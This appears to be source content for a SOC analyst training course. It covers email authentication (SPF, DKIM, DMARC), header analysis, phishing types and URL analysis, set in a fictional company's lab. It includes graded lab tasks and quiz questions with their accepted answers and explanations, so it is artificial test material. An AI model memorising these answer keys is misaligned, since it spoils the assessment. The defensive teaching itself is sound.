Received: from mail.partsfinder.example (unknown [203.0.113.47])
        by mx1.kestrelmfg.example (KestrelGW) with ESMTP id 4Wq9Ab7Cd1z
        for &lt;anovak@kestrelmfg.example&gt;; Mon, 15 Feb 2027 16:10:02 +0000
Received: from desktop-pc ([10.8.0.23])
        by mail.partsfinder.example with ESMTPSA id 9be0c2
        for &lt;anovak@kestrelmfg.example&gt;; Mon, 15 Feb 2027 16:09:58 +0000</pre>
<ol>
<li>Bottom line: a client on a private address (10.8.0.23) submitted the message to <code>mail.partsfinder.example</code>. Kestrel cannot verify this line. A sender can write any Received lines it likes below the point where it connected to you.</li>
<li>Middle line: written by Kestrel's own gateway. It says the connecting IP was <strong>203.0.113.47</strong> and reverse DNS returned nothing (<code>unknown</code>), while the sender called itself <code>mail.partsfinder.example</code> in HELO. This is the <strong>first trustworthy hop</strong>: the IP that really handed the message to Kestrel.</li>
<li>Top line: the internal relay from the gateway to Exchange.</li>
</ol>
<p>That middle line is the one you look up in threat intelligence, block, and search for in the mail trace. Also check the timestamps: big gaps between hops, a <code>Date</code> header far from the first Received time, or a time zone that does not fit the claimed sender can all be clues. Convert everything to UTC before you compare; <code>-0600</code> is Kestrel's winter offset.</p>
<div class="callout"><strong>Analyst tip:</strong> Always work from the original message (an .eml or .msg file, or the "view message source" option), never from a forwarded copy. Forwarding replaces the headers with your own, and the evidence is gone.</div>

<h4>SPF: is this server allowed to send for this domain?</h4>
<div class="lesson-video" data-video="w06d1-spf-dkim-dmarc"></div>
<p><strong>Sender Policy Framework</strong> (SPF, RFC 7208) lets a domain publish, in a DNS TXT record, the list of servers allowed to send mail using that domain in the envelope. The receiver takes the domain from <strong>MAIL FROM</strong> (or from HELO when MAIL FROM is empty, as in bounces), fetches its SPF record, and checks the connecting IP against it.</p>
<pre class="data">kestrelmfg.example.  TXT  "v=spf1 ip4:203.0.113.15 ip4:203.0.113.5 -all"
partsfinder.example. TXT  "v=spf1 mx include:_spf.esp-mailer.example ~all"</pre>
<table>
<tr><th>Mechanism</th><th>Matches when the connecting IP...</th></tr>
<tr><td><code>ip4:</code> / <code>ip6:</code></td><td>is in the listed address or range.</td></tr>
<tr><td><code>a</code></td><td>is an A/AAAA address of the domain.</td></tr>
<tr><td><code>mx</code></td><td>is an address of one of the domain's MX hosts.</td></tr>
<tr><td><code>include:</code></td><td>passes the SPF record of another domain (used for mail services; a Microsoft 365 tenant typically includes <code>spf.protection.outlook.com</code>).</td></tr>
<tr><td><code>all</code></td><td>always matches. It goes last and sets the default answer.</td></tr>
</table>
<p>Each mechanism can carry a <strong>qualifier</strong> that decides the result when it matches:</p>
<table>
<tr><th>Qualifier</th><th>Result</th><th>Meaning</th></tr>
<tr><td><code>+</code> (default)</td><td>pass</td><td>Authorized.</td></tr>
<tr><td><code>-</code></td><td>fail</td><td>Not authorized; the domain asks you to reject. <code>-all</code> is "hard fail".</td></tr>
<tr><td><code>~</code></td><td>softfail</td><td>Probably not authorized; accept but treat as suspicious. <code>~all</code> is common while a domain is still finding all its senders.</td></tr>
<tr><td><code>?</code></td><td>neutral</td><td>No statement either way.</td></tr>
</table>
<p>Other results you will see: <strong>none</strong> (the domain has no SPF record), <strong>temperror</strong> (a DNS timeout; try again), and <strong>permerror</strong> (the record is broken, for example two SPF records or more than <strong>10 DNS lookups</strong>; <code>include</code>, <code>a</code>, <code>mx</code>, <code>ptr</code>, <code>exists</code> and <code>redirect</code> each cost a lookup).</p>
<p>Worked example: mail.partsfinder.example (203.0.113.47) sends a message with MAIL FROM <code>tbrennan@kestrelmfg.example</code>. Kestrel's record lists only 203.0.113.15 and 203.0.113.5, so the IP falls through to <code>-all</code>: <strong>spf=fail</strong>.</p>
<p>Two limits matter. First, SPF checks the envelope domain, <em>not</em> the From header the user sees, so an attacker can pass SPF for a domain they own while showing your CEO's address in From. Second, SPF breaks on plain forwarding: when a forwarder re-sends the message, the connecting IP is the forwarder's, which the original domain never listed.</p>

<h4>DKIM: was this message signed by the domain, and is it unchanged?</h4>
<p><strong>DomainKeys Identified Mail</strong> (DKIM) has the sending side sign the message with a private key. It hashes the body, then signs that hash together with a chosen list of headers. The signature travels in a <code>DKIM-Signature</code> header:</p>
<pre class="data">DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=partsfinder.example; s=sel2027;
        t=1802707795; h=from:to:subject:date:message-id;
        bh=Y2pP6m2v4Qh0r8l8m0rXJ3oT4g9kQ8wqk3e8b1o6Wq4=;
        b=dGhpcyBpcyBub3QgYSByZWFsIHNpZ25hdHVyZSBidXQgaXQgbG9va3MgbGlrZSBvbmU=</pre>
<table>
<tr><th>Tag</th><th>Meaning</th></tr>
<tr><td><code>d=</code></td><td>Signing domain. This is the domain DKIM authenticates.</td></tr>
<tr><td><code>s=</code></td><td>Selector: which of the domain's keys was used. A domain can publish many.</td></tr>
<tr><td><code>a=</code></td><td>Algorithm, normally <code>rsa-sha256</code>.</td></tr>
<tr><td><code>c=</code></td><td>Canonicalization (how strictly whitespace and case changes are tolerated), header/body.</td></tr>
<tr><td><code>h=</code></td><td>The headers that were signed. If From is not in this list the signature is useless for trust.</td></tr>
<tr><td><code>bh=</code></td><td>Hash of the body.</td></tr>
<tr><td><code>b=</code></td><td>The signature itself.</td></tr>
<tr><td><code>t=</code></td><td>Signing time as a Unix timestamp.</td></tr>
</table>
<p>To verify, the receiver builds the DNS name <code>selector._domainkey.domain</code> (here <code>sel2027._domainkey.partsfinder.example</code>), fetches the TXT record holding the public key (<code>v=DKIM1; k=rsa; p=MIIBIjANBgkq...</code>), recomputes the body hash, and checks the signature. Results are <strong>pass</strong>, <strong>fail</strong> (the body hash or signature does not verify, so something changed), <strong>none</strong> (not signed), and <strong>temperror</strong>/<strong>permerror</strong> (key lookup problems).</p>
<p>DKIM survives forwarding, because the signature travels inside the message. It breaks when something in the path modifies the signed content, such as a mailing list adding a footer or a gateway rewriting links in the body. And like SPF, a DKIM pass only proves that <em>some</em> domain signed the message. A message can carry several signatures (the brand's and the mail service's). None of them says anything about the From header by itself.</p>

<h4>DMARC: does the domain the user sees match the domain that was authenticated?</h4>
<p><strong>Domain-based Message Authentication, Reporting and Conformance</strong> (DMARC, RFC 7489) ties SPF and DKIM to the <strong>From header</strong> domain. The domain owner publishes a policy at <code>_dmarc.domain</code>:</p>
<pre class="data">_dmarc.kestrelmfg.example. TXT "v=DMARC1; p=quarantine; rua=mailto:dmarc-rua@kestrelmfg.example; adkim=r; aspf=r"</pre>
<table>
<tr><th>Tag</th><th>Meaning</th></tr>
<tr><td><code>p=</code></td><td>Policy for mail that fails: <code>none</code> (monitor only, deliver normally), <code>quarantine</code> (treat as suspicious, usually Junk folder or gateway quarantine), <code>reject</code> (refuse during SMTP).</td></tr>
<tr><td><code>sp=</code></td><td>Policy for subdomains, if different.</td></tr>
<tr><td><code>pct=</code></td><td>Percentage of failing mail the policy applies to (used while rolling out).</td></tr>
<tr><td><code>rua=</code></td><td>Where receivers send daily <strong>aggregate</strong> reports (XML counts of pass and fail by source IP).</td></tr>
<tr><td><code>ruf=</code></td><td>Where to send <strong>failure</strong> (forensic) reports for single messages. Many receivers do not send them.</td></tr>
<tr><td><code>adkim=</code> / <code>aspf=</code></td><td>Alignment mode for DKIM and SPF: <code>r</code> relaxed (default) or <code>s</code> strict.</td></tr>
</table>
<p><strong>Alignment</strong> is the key idea. A DMARC pass needs at least one of these:</p>
<ul>
<li>SPF passed <em>and</em> the MAIL FROM domain aligns with the From header domain, or</li>
<li>DKIM passed <em>and</em> the <code>d=</code> domain aligns with the From header domain.</li>
</ul>
<p>Relaxed alignment means the two share the same organizational domain (<code>em.fprairiebank.example</code> aligns with <code>fprairiebank.example</code>). Strict means they must be identical. Examples, with From <code>statements@fprairiebank.example</code>:</p>
<table>
<tr><th>SPF result (MAIL FROM domain)</th><th>DKIM result (d=)</th><th>DMARC</th><th>Why</th></tr>
<tr><td>pass (em.esp-mailer.example)</td><td>pass (fprairiebank.example)</td><td>pass</td><td>SPF is not aligned, but DKIM is aligned and passed.</td></tr>
<tr><td>pass (em.esp-mailer.example)</td><td>pass (esp-mailer.example)</td><td>fail</td><td>Both passed, but neither domain aligns with From.</td></tr>
<tr><td>pass (bounce.fprairiebank.example)</td><td>none</td><td>pass</td><td>SPF passed and aligns under relaxed mode.</td></tr>
<tr><td>fail</td><td>fail</td><td>fail</td><td>Nothing authenticated.</td></tr>
</table>
<p>When DMARC fails, the receiver applies the domain owner's <code>p=</code> value, though a receiver may override it with local policy. A domain at <code>p=none</code> gets reports but no protection, which is why attackers like to spoof domains that never moved past <code>p=none</code>. A domain with no DMARC record returns <strong>dmarc=none</strong>.</p>

<h4>Reading Authentication-Results</h4>
<p>Your gateway sums everything up in one header. Read it before anything else:</p>
<pre class="data">Authentication-Results: mx1.kestrelmfg.example;
        spf=pass (domain of bounces@em.esp-mailer.example designates 198.51.100.36 as permitted sender) smtp.mailfrom=em.esp-mailer.example;
        dkim=pass header.d=fprairiebank.example header.s=esp1 header.b=kP2v8sQw;
        dmarc=pass (p=reject dis=none) header.from=fprairiebank.example</pre>
<ul>
<li><code>smtp.mailfrom</code> is the envelope domain SPF checked. <code>header.d</code> and <code>header.s</code> are the DKIM domain and selector. <code>header.from</code> is the domain DMARC protected.</li>
<li><code>p=</code> is the published policy; <code>dis=</code> is the disposition actually applied to this message.</li>
<li>Microsoft 365 adds its own <code>compauth</code> (composite authentication) result, which blends these checks with Microsoft's own signals.</li>
</ul>

<h4>What passing authentication does not tell you</h4>
<p>SPF, DKIM and DMARC answer "did this domain really send this?" They never answer "should I trust this domain?" The three most common phishing patterns all pass authentication cleanly:</p>
<ul>
<li><strong>Lookalike domains:</strong> the attacker registers <code>co1dwaterbearings.example</code> (digit 1 instead of the letter l), publishes SPF, DKIM and DMARC for it, and passes everything. Check the domain age in WHOIS: a domain registered three days ago that claims to be a long-time supplier is a strong signal.</li>
<li><strong>Display-name spoofing:</strong> <code>"Tom Brennan" &lt;tom.brennan.kmfg@freemail.example&gt;</code> passes for freemail.example. Outlook may show only "Tom Brennan".</li>
<li><strong>Compromised real accounts:</strong> when a real supplier's mailbox is taken over (vendor email compromise), the mail comes from the real server and passes everything.</li>
</ul>
<p>Authentication results are one input to the verdict. Content (urgency, payment changes, credential requests), sender history (first-time sender?), domain age, Reply-To mismatches and the links and attachments carry the rest.</p>

<h4>A workflow for a reported email</h4>
<ol>
<li>Get the original message with full headers.</li>
<li>Read <code>Authentication-Results</code> from your own gateway: SPF, DKIM, DMARC, and which domains each checked.</li>
<li>Walk the Received chain bottom-up and record the first trustworthy hop's IP and HELO name.</li>
<li>Compare From, Return-Path and Reply-To. Note any display-name tricks and decode any encoded subject.</li>
<li>Look up every sender domain: WHOIS age, reputation, lookalike of a supplier or of <code>kestrelmfg.example</code>?</li>
<li>Extract the links and attachments for tomorrow's analysis (do not click or open them on your workstation).</li>
<li>Decide a verdict: <strong>malicious</strong> (phishing, BEC, malware), <strong>spam</strong>, <strong>legitimate</strong>, or <strong>authorized simulation</strong> (Kestrel's phishing-awareness vendor).</li>
<li>For malicious mail, search the mail trace for every other recipient before you close anything. One reported email is usually one of many.</li>
</ol>
<div class="callout"><strong>Exam tip:</strong> Expect a header excerpt with a question like "which IP is the true origin" or "why did DMARC fail". Remember: the first Received line added by the organization's own server holds the trustworthy sending IP; SPF checks the envelope sender; DKIM checks d=; DMARC checks alignment with the From header; p=none means monitor only.</div>
` },
      lab: {
        title: 'Monday queue: eleven reported emails and gateway alerts',
        intro: `<p>Monday 2027-02-15, 07:00 CST. Over the morning the phishing report button and the email gateway fill the <strong>Monday queue</strong> in the SOC Console with eleven tickets, KST-6101 to KST-6111. Work them as you would on the job. Every ticket has <strong>Investigate</strong> buttons: the raw header in the Kestrel Header Analyzer, saved searches over Monday's mail trace and proxy log in Kestrel Search, and Kestrel Identity Admin where an account may be involved. Decide each ticket from what the tools show, not from the reporter's opinion or the gateway's verdict.</p>
<p>Ticket times are CST. Header and log times are UTC, six hours ahead. Kestrel's gateway is <code>mx1.kestrelmfg.example</code> (203.0.113.15), and Kestrel publishes <code>v=DMARC1; p=quarantine</code> for kestrelmfg.example. The graded tasks below come from the same investigations.</p>`,
        console: 'w6-queue',
        tools: [
          { id: 'mailhdr', scenario: 'w06-queue', label: 'Open Kestrel Header Analyzer (Monday queue)' },
          { id: 'identity', scenario: 'w06-queue', label: 'Open Kestrel Identity Admin (Monday)' },
          { id: 'decoder', scenario: 'w06-obfuscated', label: 'Open CyberChef' }
        ],
        search: { datasets: ['w06-mail-trace-2027-02-15', 'w06-proxy-2027-02-15'], query: 'index=email sourcetype=kestrel:mailtrace | stats count dc(recipient) AS recipients BY from_header status | sort - count', earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' },
        files: [
          { name: 'w06-mail-trace-2027-02-15.csv', path: 'data/labs/w06/w06-mail-trace-2027-02-15.csv', note: 'Gateway message trace for Monday 2027-02-15, inbound and outbound, 219 rows. Times UTC.' },
          { name: 'w06-proxy-2027-02-15.csv', path: 'data/labs/w06/w06-proxy-2027-02-15.csv', note: 'Web proxy log for Monday 2027-02-15, 320 rows. Times UTC.' }
        ],
        steps: [
          { text: 'Open the SOC Console and read the whole Monday queue before opening a ticket: ID, time, source and tool severity. Open the Header Analyzer and read its scenario steps, then run this lab\'s starter search to see what mail arrived today.', min: 5 },
          { text: 'Work KST-6101 to KST-6103. For each, read the header in the Header Analyzer (hops, From and Return-Path, which domain SPF and DKIM checked) and run the ticket\'s mail trace search before you choose a disposition. Answer task 3.', min: 18 },
          { text: 'Work KST-6104. Run the proxy search, then open Identity Admin and read the sign-ins, inbox rules and mailbox audit for anyone who submitted the form. Contain the account in an order that keeps the attacker out, advance the clock, and check what the attacker gets. Answer tasks 4 and 5.', min: 13 },
          { text: 'Work KST-6105 to KST-6107. For KST-6105, write down what the proxy log and the sign-in log can and cannot prove about a QR code. Answer tasks 1 and 2 from KST-6106.', min: 16 },
          { text: 'Work KST-6108 and KST-6109. Put the KST-6108 header beside KST-6103 and list every difference. Answer task 6.', min: 12 },
          { text: 'Work KST-6110 and KST-6111, then write a five-line handoff for the afternoon shift: open escalations, blocks requested, purges requested and who still needs a call.', min: 12 }
        ],
        tasks: [
          { q: 'KST-6106: open the message in the Header Analyzer. What dollar amount does the decoded subject ask for? (digits only is fine)', accept: ['48,750', '$48,750', '48750', '$48750', '48,750.00', '$48,750.00'], hint: 'The Summary tab decodes RFC 2047 subjects. In CyberChef, MIME Decoding reads the whole header, or use From Base64 on only the text between ?B? and ?=.', explain: 'VXJnZW50OiB3aXJlICQ0OCw3NTAgdG9kYXk= decodes to "Urgent: wire $48,750 today". Encoding a plain-English subject is a filter-evasion trick: a keyword rule looking for "wire" in the subject never sees the word.' },
          { q: 'KST-6106: which IP address actually delivered the message to Kestrel (the connecting IP in the first hop written by Kestrel\'s gateway)?', accept: ['203.0.113.48', '203.0.113[.]48'], hint: 'Received hops tab: find the hop received by mx1.kestrelmfg.example and read the IP in square brackets.', explain: 'The Received header added by Kestrel\'s gateway records the connecting IP 203.0.113.48 (no reverse DNS, HELO "exec-relay.test"). The hop below it, with 10.0.0.14 and WIN-8QK2M1, was written by the attacker\'s side and cannot be verified. The top hop is Kestrel\'s internal relay.' },
          { q: 'KST-6103: in Kestrel Search, how many distinct Kestrel recipients received any message from co1dwaterbearings.example on Monday, whatever its status?', accept: ['6', 'six'], hint: 'Search the mail trace for envelope_sender="*@co1dwaterbearings.example" and count distinct recipients with stats dc(recipient).', explain: 'Six: five Finance users were sent the quarantined macro document at 07:41 CST (KST-6102), mreyes received the remittance change at 08:20, and dlang, already counted, received the delivered follow-up "RE: Updated remittance details" at 08:31. Counting rows (7) double-counts dlang. One actor, one lookalike domain, two lures: that is why you search the sender domain, not just the reported message.' },
          { q: 'KST-6104: which user submitted the form on the fake benefits page (a POST in the proxy log)?', accept: ['jortiz', 'jortiz@kestrelmfg.example', 'kestrel\\jortiz', 'Javier Ortiz'], hint: 'Proxy search on url="*kestrelmfg-hr.example*". GET means the page loaded; POST means the form was sent.', explain: 'jortiz loaded the page at 08:58 CST and POSTed to /enroll/session at 09:03:12 CST. pjordan and nsantos only loaded the page. The POST is the line between "clicked" and "submitted credentials".' },
          { q: 'KST-6104: in Kestrel Identity Admin, which mailbox folder does the attacker\'s inbox rule move messages to?', accept: ['Conversation History', 'conversationhistory', 'conversation history folder'], hint: 'Open the user\'s Mailbox tab, or the mailbox audit filtered on the attacker\'s IP: read the MoveToFolder parameter.', explain: 'At 15:12:30 UTC, from 198.51.100.233, the attacker created a rule named "." that moves anything mentioning password, phishing, security or suspicious to Conversation History and marks it read. It hides the SOC\'s and IT\'s warnings from the victim (T1564.008). Remove it only after you revoke the attacker\'s sessions and reset the password, or the attacker recreates it.' },
          { q: 'KST-6109: which Kestrel user replied to the impersonator?', accept: ['lnguyen', 'lnguyen@kestrelmfg.example', 'kestrel\\lnguyen', 'Linh Nguyen'], hint: 'In the mail trace, look for direction=Outbound with the freemail address as recipient.', explain: 'lnguyen replied at 10:58 CST ("RE: Are you at your desk?"). The other six recipients did not. Replying is how gift card scams start, so the next step is a phone call to lnguyen, not an email, before any gift card codes change hands.' }
        ]
      },
      check: { questions: [
        { q: 'An analyst reviews a reported email with four Received headers. Which header holds the most trustworthy source IP for the sender?', options: ['The bottom Received header, because it was added closest to the sender', 'The top Received header, because it was added last and is the most recent', 'The first Received header added by the organization\'s own mail gateway', 'The X-Originating-IP header, because the sending client records its own IP'], answer: 2, explain: 'Anything below the point where the message entered your own infrastructure was written by the sender\'s side and can be forged. The Received header your gateway wrote records the IP that actually connected. The top header is usually an internal hop. X-Originating-IP is written by the sender\'s own client or server, so it can be forged too.' },
        { q: 'A message passes SPF for bulk-sender.test, has no DKIM signature, and shows From: ceo@kestrelmfg.example. Kestrel publishes p=reject. What happens?', options: ['DMARC passes, because SPF passed and DMARC needs only one passing check', 'DMARC is not evaluated, because it requires a DKIM signature to be present', 'The message is delivered with a warning banner, because SPF passed for the envelope sender', 'DMARC fails because the passing SPF domain does not align with From, so it is rejected'], answer: 3, explain: 'DMARC needs an aligned pass. SPF passed, but for bulk-sender.test, which does not align with kestrelmfg.example. With no DKIM, nothing aligned, so DMARC fails and p=reject applies.' },
        { q: 'Which SPF record ending tells receivers to treat unlisted senders as a hard fail?', options: ['?all', '~all', '+all', '-all'], answer: 3, explain: '-all is the fail qualifier. ~all is softfail, ?all is neutral, and +all would authorize every IP on the internet, which is a serious misconfiguration.' },
        { q: 'A DKIM-Signature header contains d=fprairiebank.example; s=esp1. Where is the public key published?', options: ['esp1._domainkey.fprairiebank.example', '_dmarc.fprairiebank.example', 'fprairiebank.example SPF record', 'esp1.fprairiebank.example MX record'], answer: 0, explain: 'DKIM keys are TXT records at selector._domainkey.domain.' },
        { q: 'A supplier\'s legitimate newsletter starts failing DKIM after Kestrel\'s new mailing list software began adding a footer. What is the MOST likely cause?', options: ['The supplier rotated its DKIM key and removed the old selector', 'The footer changed the signed body, so the body hash no longer matches', 'SPF now fails at the list server, and a failed SPF invalidates DKIM', 'The list software strips the DKIM-Signature header before delivery'], answer: 1, explain: 'DKIM signs a hash of the body. Any change to the signed content in transit makes verification fail. ARC exists so intermediaries like mailing lists can vouch for the original results.' },
        { q: 'A company has just deployed DMARC and wants reports on who sends mail as its domain without affecting delivery. Which record fits?', options: ['v=DMARC1; p=reject; rua=mailto:dmarc@company.example', 'v=DMARC1; p=quarantine; pct=100; rua=mailto:dmarc@company.example', 'v=DMARC1; p=none; rua=mailto:dmarc@company.example', 'v=spf1 include:_spf.company.example -all'], answer: 2, explain: 'p=none is monitor-only, and rua= is where aggregate reports go. Once the reports show all legitimate senders are aligned, the company should move to quarantine and then reject.' },
        { q: 'An email from "Accounts Payable" <ap@co1dwaterbearings.example> passes SPF, DKIM and DMARC. The real supplier is coldwaterbearings.example. What is the BEST conclusion?', options: ['A lookalike domain the attacker controls; authentication proves only that this domain sent it', 'The message is authentic, because SPF, DKIM and DMARC all passed for the domain that sent it', 'The supplier\'s DKIM private key was stolen and used to sign the attacker\'s message', 'The gateway is misconfigured, because a lookalike of a known supplier domain should have failed DMARC'], answer: 0, explain: 'Authentication proves the sending domain, not its trustworthiness. Attackers register lookalikes and configure SPF, DKIM and DMARC so everything passes. Domain age and the lookalike spelling are the real indicators.' },
        { q: 'A reported email has From: "Tom Brennan" <tbrennan@kestrelmfg.example> and Reply-To: <t.brennan.exec@quickmail-box.test>. What does this pattern MOST likely indicate?', options: ['A mailing list that sets Reply-To so that answers go back to the whole list address', 'A BEC attempt that sends the victim\'s replies to an attacker-controlled mailbox', 'An out-of-office reply generated by the executive\'s personal phone', 'A misconfigured Exchange connector that rewrites Reply-To on relay'], answer: 1, explain: 'The attacker spoofs the executive in From but cannot receive replies there, so Reply-To sends the victim\'s answer to a mailbox the attacker controls.' },
        { q: 'The Subject header reads =?UTF-8?B?UGF5bWVudCBkdWU=?=. What should the analyst do to read it?', options: ['Base64-decode the text between ?B? and ?=', 'URL-decode the whole header, then read the text', 'Run it through a hash calculator to recover the text', 'Nothing; it is encrypted'], answer: 0, explain: 'B in an encoded word means Base64 (Q means quoted-printable). This one decodes to "Payment due".' },
        { q: 'Which statement about SPF is correct?', options: ['SPF validates the From header address that the user sees in the mail client', 'SPF signs the message body', 'SPF validates the envelope sender (MAIL FROM) domain against the connecting IP', 'SPF survives forwarding, because the signature travels with the message to each hop'], answer: 2, explain: 'SPF checks whether the connecting IP is authorized for the MAIL FROM (or HELO) domain. It never looks at the From header, has no signature, and usually breaks on forwarding. DKIM is the one that signs and survives forwarding.' }
      ] },
      submit: {
        prompt: 'Write the full ticket note for KST-6103 (the remittance change to mreyes) as you would post it in the SOC case. Include: verdict and severity, the sender domain and why it is suspicious, the authentication results from the Header Analyzer and why they do not make the message safe, the domain age evidence, what your mail trace search found about other messages from the same sender, the immediate business action (what Purchasing and Accounts Payable must do with the payment change), and the blocks and purges you request.',
        minWords: 200,
        rubric: ['States a clear verdict and severity with a reason', 'Explains the lookalike domain and the domain-age evidence', 'Explains why SPF, DKIM and DMARC passing does not mean legitimate', 'Uses the mail trace: links KST-6102 and the delivered follow-up to dlang, and requests the domain block and purges', 'Gives a concrete business action (out-of-band verification, hold payment change)']
      }
    },
    {
      n: 2,
      title: 'URLs and attachments',
      summary: 'Static and sandbox analysis of 6 attachments and 6 URLs; extract every IOC.',
      learn: { html: `
<p>Yesterday you decided who really sent a message. Today you decide what the message wants the user to do: open a link, open a file, or simply reply. Most of the damage comes from the link or the attachment, so this is where a phishing investigation turns into indicators (IOCs) you can block and search for.</p>

<h4>Phishing types the SOC sees</h4>
<table>
<tr><th>Type</th><th>What happens</th><th>What gives it away</th><th>ATT&amp;CK</th></tr>
<tr><td>Credential harvesting</td><td>A link leads to a fake sign-in page that posts the password to the attacker.</td><td>New domain, brand logo on a non-brand host, form posting off-site.</td><td>T1566.002 Spearphishing Link</td></tr>
<tr><td>Adversary-in-the-middle (AiTM) kit</td><td>A reverse proxy sits between the user and the real sign-in service. The user sees the genuine page (often with the company's own branding), completes MFA, and the proxy keeps the password and the <strong>session cookie</strong>.</td><td>Real-looking page on an odd domain; in sign-in logs, a success from the proxy's IP seconds after the click, then reuse of the token from that IP.</td><td>T1557 Adversary-in-the-Middle, T1539 Steal Web Session Cookie</td></tr>
<tr><td>Business email compromise (BEC)</td><td>No link or file. A short message from a "boss" or "supplier" asks for a wire, gift cards, or a payroll change.</td><td>Urgency, secrecy, Reply-To to an outside mailbox, free-mail or lookalike sender.</td><td>T1684.001 Social Engineering: Impersonation</td></tr>
<tr><td>Invoice and vendor payment fraud</td><td>A "supplier" asks to change bank details or sends a fake overdue invoice.</td><td>Lookalike or newly registered domain, or a real supplier mailbox that was compromised.</td><td>T1684.001 Social Engineering: Impersonation</td></tr>
<tr><td>QR code phishing</td><td>A QR code in a PDF or image leads to a phishing page.</td><td>The URL is inside an image, so gateway link scanning misses it, and the victim scans it with a personal phone outside Kestrel's proxy and EDR.</td><td>T1566.001 or T1566.002</td></tr>
<tr><td>OAuth consent phishing</td><td>The link goes to the <em>real</em> Microsoft sign-in, which asks the user to grant permissions to an attacker's app. Clicking Accept gives the app tokens to read mail or files.</td><td>Consent screen for an unverified app asking for mail or file scopes plus <code>offline_access</code>.</td><td>T1528 Steal Application Access Token</td></tr>
<tr><td>HTML smuggling</td><td>An HTML file or page carries the payload as encoded data and uses JavaScript to build the file inside the browser and save it.</td><td>Large Base64 string, <code>atob</code>, <code>Blob</code>, and an <code>a.download</code> file name in the script.</td><td>T1027.006 HTML Smuggling</td></tr>
</table>
<p>Two of these defeat controls people assume are enough. An AiTM kit defeats push, SMS and code-based MFA, because the user really does complete MFA, through the proxy. Phishing-resistant methods (FIDO2 security keys, passkeys, Windows Hello for Business) are bound to the real site's origin, so they will not complete on the proxy's domain. OAuth consent phishing never steals a password at all, so resetting the password does not remove the attacker; you have to revoke the app's consent and its tokens.</p>

<h4>Reading a URL</h4>
<pre class="data">https://user@login.kestrelmfg.example.sso-review.test:8443/common/oauth2?client=office#anNtaXRo
scheme  userinfo  |-------- host --------------------|  port  |--- path ---| |-query-| |fragment|</pre>
<ul>
<li><strong>Registered domain:</strong> read the host from the right. The part a person can register is the label just left of the public suffix: here <code>sso-review.test</code>. Everything to its left (<code>login.kestrelmfg.example.</code>) is a subdomain the attacker chose to look trustworthy.</li>
<li><strong>Userinfo:</strong> anything before <code>@</code> in the authority is a user name, not the host. <code>https://kestrelmfg.example@evil.test/</code> goes to evil.test.</li>
<li><strong>Query:</strong> parameters after <code>?</code>. Look for a second URL inside (<code>?url=</code>, <code>?target=</code>, <code>?redirect=</code>), often URL-encoded (<code>%3A%2F%2F</code> is <code>://</code>).</li>
<li><strong>Fragment:</strong> everything after <code>#</code> stays in the browser and is <em>not</em> sent to the server, so it never appears in proxy logs. Phishing kits put the victim's email address there, often Base64-encoded, so the page can pre-fill the user name.</li>
</ul>

<h4>Defanging</h4>
<p>When you write a malicious URL in a ticket, chat or report, <strong>defang</strong> it so nobody clicks it and no tool turns it into a live link: <code>https</code> becomes <code>hxxps</code>, and dots in the domain become <code>[.]</code>, as in <code>hxxps://sso-review[.]test/common</code>. IPs get the same treatment: <code>192.0.2[.]80</code>. CyberChef's <strong>Defang URL</strong> operation (the same CyberChef you will use at work) does this in bulk. Refang only inside analysis tools that need the real value.</p>

<h4>Lookalike domains</h4>
<table>
<tr><th>Technique</th><th>Example against kestrelmfg.example</th></tr>
<tr><td>Typosquatting (missing, swapped or extra letter)</td><td>kestrelmgf.example, kestrelmfgg.example</td></tr>
<tr><td>Character substitution</td><td>kestre1mfg.example (digit 1), kestrelrnfg.example (rn for m)</td></tr>
<tr><td>Homoglyph (IDN) domain</td><td>k<strong>е</strong>strelmfg.example with a Cyrillic е, stored in DNS as punycode <code>xn--kstrelmfg-g0h.example</code></td></tr>
<tr><td>Combosquatting (brand plus a word)</td><td>kestrelmfg-hr.example, kestrelmfg-payroll.example</td></tr>
<tr><td>Subdomain abuse</td><td>kestrelmfg.example.sso-review.test</td></tr>
<tr><td>Different TLD</td><td>kestrelmfg.test</td></tr>
</table>
<p>Internationalized domain names (IDNs) are stored in DNS as <strong>punycode</strong>, an ASCII form that starts with <code>xn--</code>. Browsers often show the Unicode form if all characters come from one script, which is what makes homoglyphs dangerous. When you see <code>xn--</code> in a log, decode it (CyberChef's <strong>From Punycode</strong> with "Internationalised domain name" ticked, or the IDN functions built into most programming languages) and compare it with the brand it resembles.</p>

<h4>Redirect chains</h4>
<p>The link in the email is rarely the phishing page. Attackers chain hops: a URL shortener or tracking link, an <strong>open redirect</strong> on a legitimate site (a page like <code>/redirect?target=</code> that forwards anywhere), a compromised site, and finally the landing page. Redirects happen through HTTP status codes (301, 302, 303, 307, 308 with a <code>Location</code> header), HTML meta refresh, or JavaScript (<code>window.location</code>). Each hop helps the attacker: the first domain has good reputation, scanners give up, and the kit can filter visitors by IP, country, user agent or a CAPTCHA so security sandboxes see a harmless page while real victims get the phish.</p>
<p>To follow a chain safely, use a URL scanning service or an isolated analysis host, never your workstation on Kestrel's network: visiting the page from 203.0.113.5 tells the attacker that Kestrel is investigating, and some kits log or block repeat visitors. From an analysis box, <code>curl -sI hxxps://...</code> (refanged) shows a single hop's status and <code>Location</code> header without rendering anything.</p>

<h4>Reading a URLScan-style report</h4>
<p>URLScan.io and similar services load the URL in a real browser and record everything. The fields that matter:</p>
<table>
<tr><th>Field</th><th>What to look for</th></tr>
<tr><td>Submitted vs effective URL</td><td>Where the chain ended. The effective URL's registered domain is your main IOC.</td></tr>
<tr><td>Redirects</td><td>Every hop is an IOC and a possible block.</td></tr>
<tr><td>Main IP, ASN, country</td><td>Hosting infrastructure; pivot to other domains on the same IP.</td></tr>
<tr><td>TLS certificate</td><td>Issued in the last few days to a new domain is a strong signal.</td></tr>
<tr><td>Domain age</td><td>Days old is suspicious; years old is normal (but compromised sites are old).</td></tr>
<tr><td>Page title and screenshot</td><td>Brand impersonation: a Microsoft or Kestrel sign-in on a host that is neither.</td></tr>
<tr><td>Form actions and requests</td><td>Where a submitted password goes.</td></tr>
<tr><td>Verdict</td><td>"No classification" is not "safe". It often means the kit hid from the scanner.</td></tr>
</table>
<div class="callout"><strong>Analyst tip:</strong> Public scans are visible to everyone. If a URL contains a victim's email address, a token, or a document ID, submit it as unlisted or private, or remove that part first. Otherwise you have published the victim's address and possibly a live session link.</div>

<h4>Attachments: what is dangerous now</h4>
